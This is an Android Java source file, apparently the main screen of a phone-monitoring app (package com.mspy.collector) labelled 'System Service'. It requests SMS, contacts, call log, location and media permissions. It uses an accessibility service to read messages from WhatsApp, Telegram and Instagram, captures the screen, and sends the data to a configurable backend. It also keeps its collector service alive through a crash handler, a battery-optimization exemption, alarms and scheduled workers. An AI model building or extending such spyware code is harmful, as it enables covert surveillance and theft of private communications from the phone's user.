package com.mspy.collector;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Bundle;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.text.TextUtils;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import com.mspy.collector.services.AccessibilityCollectorService;
import com.mspy.collector.services.CollectorService;
import com.mspy.collector.services.CollectorWorker;
import com.mspy.collector.services.ScreenshotService;

public class MainActivity extends Activity {
    private static final int PERM_REQUEST = 100;
    private static final int SCREENSHOT_REQUEST = 77;
    private static final int BATTERY_OPT_REQUEST = 88;
    private static final String[] PERMISSIONS = buildPermissions();

    private static String[] buildPermissions() {
        java.util.List<String> list = new java.util.ArrayList<>();
        list.add(Manifest.permission.READ_SMS);
        list.add(Manifest.permission.READ_CONTACTS);
        list.add(Manifest.permission.READ_CALL_LOG);
        list.add(Manifest.permission.ACCESS_FINE_LOCATION);
        list.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        list.add(Manifest.permission.POST_NOTIFICATIONS);
        list.add(Manifest.permission.READ_CALENDAR);
        list.add(Manifest.permission.ACCESS_WIFI_STATE);
        if (Build.VERSION.SDK_INT >= 33) {
            list.add(Manifest.permission.READ_MEDIA_IMAGES);
            list.add(Manifest.permission.READ_MEDIA_VIDEO);
        } else {
            list.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        return list.toArray(new String[0]);
    }

    private TextView statusTextView;
    private EditText urlEditText;
    private ApiClient apiClient;
    private final Handler handler = new Handler(Looper.getMainLooper());

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        apiClient = new ApiClient(this);

        // Proteção global contra fechamento e travamento do app
        Thread.setDefaultUncaughtExceptionHandler((thread, throwable) -> {
            Log.e("MSPY", "Exceção de segundo plano capturada: " + throwable.getMessage(), throwable);
            try {
                Intent intent = new Intent(this, CollectorService.class);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(intent);
                } else {
                    startService(intent);
                }
            } catch (Exception ignored) {}
        });

        ScrollView scrollView = new ScrollView(this);
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(40, 40, 40, 40);

        TextView title = new TextView(this);
        title.setText("🛡️ System Service - Status");
        title.setTextSize(22);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        title.setPadding(0, 0, 0, 20);
        layout.addView(title);

        statusTextView = new TextView(this);
        statusTextView.setTextSize(15);
        statusTextView.setPadding(20, 20, 20, 20);
        statusTextView.setBackgroundColor(0xFFE0E0E0);
        updateStatusText();
        layout.addView(statusTextView);

        addSpace(layout, 30);

        TextView urlLabel = new TextView(this);
        urlLabel.setText("URL do Servidor Backend:");
        urlLabel.setTypeface(null, android.graphics.Typeface.BOLD);
        layout.addView(urlLabel);

        urlEditText = new EditText(this);
        urlEditText.setText(apiClient.getBaseUrl());
        urlEditText.setTextSize(14);
        layout.addView(urlEditText);

        Button saveUrlBtn = new Button(this);
        saveUrlBtn.setText("💾 Salvar URL do Servidor");
        saveUrlBtn.setOnClickListener(v -> {
            String newUrl = urlEditText.getText().toString();
            apiClient.setBaseUrl(newUrl);
            Toast.makeText(this, "URL salva: " + apiClient.getBaseUrl(), Toast.LENGTH_SHORT).show();
            updateStatusText();
        });
        layout.addView(saveUrlBtn);

        addSpace(layout, 20);

        Button testBtn = new Button(this);
        testBtn.setText("🔄 Testar Envio Manual (API)");
        testBtn.setOnClickListener(v -> {
            Toast.makeText(this, "Enviando teste...", Toast.LENGTH_SHORT).show();
            new Thread(() -> {
                JsonObject testPayload = new JsonObject();
                testPayload.addProperty("app_name", "WhatsApp");
                testPayload.addProperty("package_name", "com.whatsapp");
                testPayload.addProperty("contact_name", "Teste Diagnóstico");
                testPayload.addProperty("text_content", "Mensagem de teste vinda do app de status!");
                testPayload.addProperty("timestamp", System.currentTimeMillis());

                boolean success = apiClient.sendData("/data/apps", testPayload);
                handler.post(() -> {
                    if (success) {
                        Toast.makeText(this, "✅ Sucesso! Servidor recebeu o teste.", Toast.LENGTH_LONG).show();
                    } else {
                        Toast.makeText(this, "❌ Erro ao conectar com o servidor.", Toast.LENGTH_LONG).show();
                    }
                    updateStatusText();
                });
            }).start();
        });
        layout.addView(testBtn);

        Button accBtn = new Button(this);
        accBtn.setText("♿ Ativar Serviço de Acessibilidade (Mensagens)");
        accBtn.setOnClickListener(v -> {
            Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(intent);
        });
        layout.addView(accBtn);

        Button shotBtn = new Button(this);
        shotBtn.setText("📸 Capturar Tela Agora");
        shotBtn.setOnClickListener(v -> {
            try {
                MediaProjectionManager mpm =
                        (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
                if (mpm == null) {
                    Toast.makeText(this, "❌ Captura indisponível neste aparelho", Toast.LENGTH_LONG).show();
                    return;
                }
                startActivityForResult(mpm.createScreenCaptureIntent(), SCREENSHOT_REQUEST);
            } catch (Exception e) {
                Toast.makeText(this, "Erro: " + e.getMessage(), Toast.LENGTH_LONG).show();
            }
        });
        layout.addView(shotBtn);

        Button startServiceBtn = new Button(this);
        startServiceBtn.setText("🚀 Iniciar Serviço de Coleta");
        startServiceBtn.setOnClickListener(v -> {
            try {
                startForegroundService(new Intent(this, CollectorService.class));
                Toast.makeText(this, "Serviço iniciado manualmente!", Toast.LENGTH_SHORT).show();
            } catch (Exception e) {
                Toast.makeText(this, "Erro: " + e.getMessage(), Toast.LENGTH_LONG).show();
            }
            updateStatusText();
        });
        layout.addView(startServiceBtn);

        addSpace(layout, 25);

        // Card Transparente Informativo
        TextView disclosureView = new TextView(this);
        disclosureView.setText("ℹ️ Transparência e Privacidade:\n" +
                "• Acessibilidade: Utilizada para ler mensagens e notificações de apps suportados (WhatsApp, Telegram, Instagram, etc.).\n" +
                "• Finalidade: Sincronização em tempo real com o seu painel de controle.\n" +
                "• Transmissão: Envia os dados para a URL do seu servidor configurada acima.\n" +
                "• Controle: O serviço pode ser desativado a qualquer momento nas Configurações de Acessibilidade do Android.");
        disclosureView.setTextSize(12);
        disclosureView.setTextColor(0xFF666666);
        disclosureView.setPadding(15, 15, 15, 15);
        disclosureView.setBackgroundColor(0xFFF5F5F5);
        layout.addView(disclosureView);

        scrollView.addView(layout);
        setContentView(scrollView);

        ActivityCompat.requestPermissions(this, PERMISSIONS, PERM_REQUEST);
        
        requestBatteryOptimization();
        
        com.mspy.collector.services.AlarmReceiver.scheduleNextAlarm(this);
        
        CollectorWorker.schedule(this);
        
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(new Intent(this, CollectorService.class));
            } else {
                startService(new Intent(this, CollectorService.class));
            }
        } catch (Exception e) {
            Log.w("MSPY", "Erro ao iniciar serviço: " + e.getMessage());
        }
    }
    
    private void requestBatteryOptimization() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            String packageName = getPackageName();
            android.os.PowerManager pm = (android.os.PowerManager) getSystemService(POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(packageName)) {
                Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                intent.setData(Uri.parse("package:" + packageName));
                try {
                    startActivityForResult(intent, BATTERY_OPT_REQUEST);
                } catch (Exception e) {
                    startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
                }
            }
        }
    }

    private void addSpace(LinearLayout layout, int heightDp) {
        android.view.View space = new android.view.View(this);
        int px = (int) (heightDp * getResources().getDisplayMetrics().density);
        layout.addView(space, new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, px));
    }

    private void updateStatusText() {
        boolean permsOk = true;
        for (String perm : PERMISSIONS) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                permsOk = false;
                break;
            }
        }

        boolean accessibilityOk = isAccessibilityServiceEnabled();

        StringBuilder sb = new StringBuilder();
        sb.append("• Permissões: ").append(permsOk ? "🟢 Concedidas" : "🔴 Pendentes").append("\n");
        sb.append("• Acessibilidade: ").append(accessibilityOk ? "🟢 Ativada (Mensagens OK)" : "🔴 Desativada").append("\n");
        sb.append("• Servidor API:\n  ").append(apiClient.getBaseUrl());

        if (statusTextView != null) {
            statusTextView.setText(sb.toString());
        }
    }

    private boolean isAccessibilityServiceEnabled() {
        int accessibilityEnabled = 0;
        try {
            accessibilityEnabled = Settings.Secure.getInt(
                    getContentResolver(),
                    Settings.Secure.ACCESSIBILITY_ENABLED);
        } catch (Exception e) {
            return false;
        }
        if (accessibilityEnabled == 1) {
            String serviceSetting = Settings.Secure.getString(
                    getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (serviceSetting != null) {
                TextUtils.SimpleStringSplitter splitter = new TextUtils.SimpleStringSplitter(':');
                splitter.setString(serviceSetting);
                while (splitter.hasNext()) {
                    String componentName = splitter.next();
                    if (componentName.equalsIgnoreCase(getPackageName() + "/" + AccessibilityCollectorService.class.getName())) {
                        return true;
                    }
                }
            }
        }
        return false;
    }

    @Override
    protected void onResume() {
        super.onResume();
        updateStatusText();
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == SCREENSHOT_REQUEST) {
            if (resultCode == RESULT_OK && data != null) {
                Intent svc = new Intent(this, ScreenshotService.class);
                svc.putExtra("code", resultCode);
                svc.putExtra("data", data);
                startForegroundService(svc);
                Toast.makeText(this, "Capturando tela...", Toast.LENGTH_SHORT).show();
            } else {
                Toast.makeText(this, "Captura cancelada", Toast.LENGTH_SHORT).show();
            }
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        updateStatusText();
        if (requestCode == PERM_REQUEST) {
            try {
                startForegroundService(new Intent(this, CollectorService.class));
            } catch (Exception ignored) {}
        }
    }
}
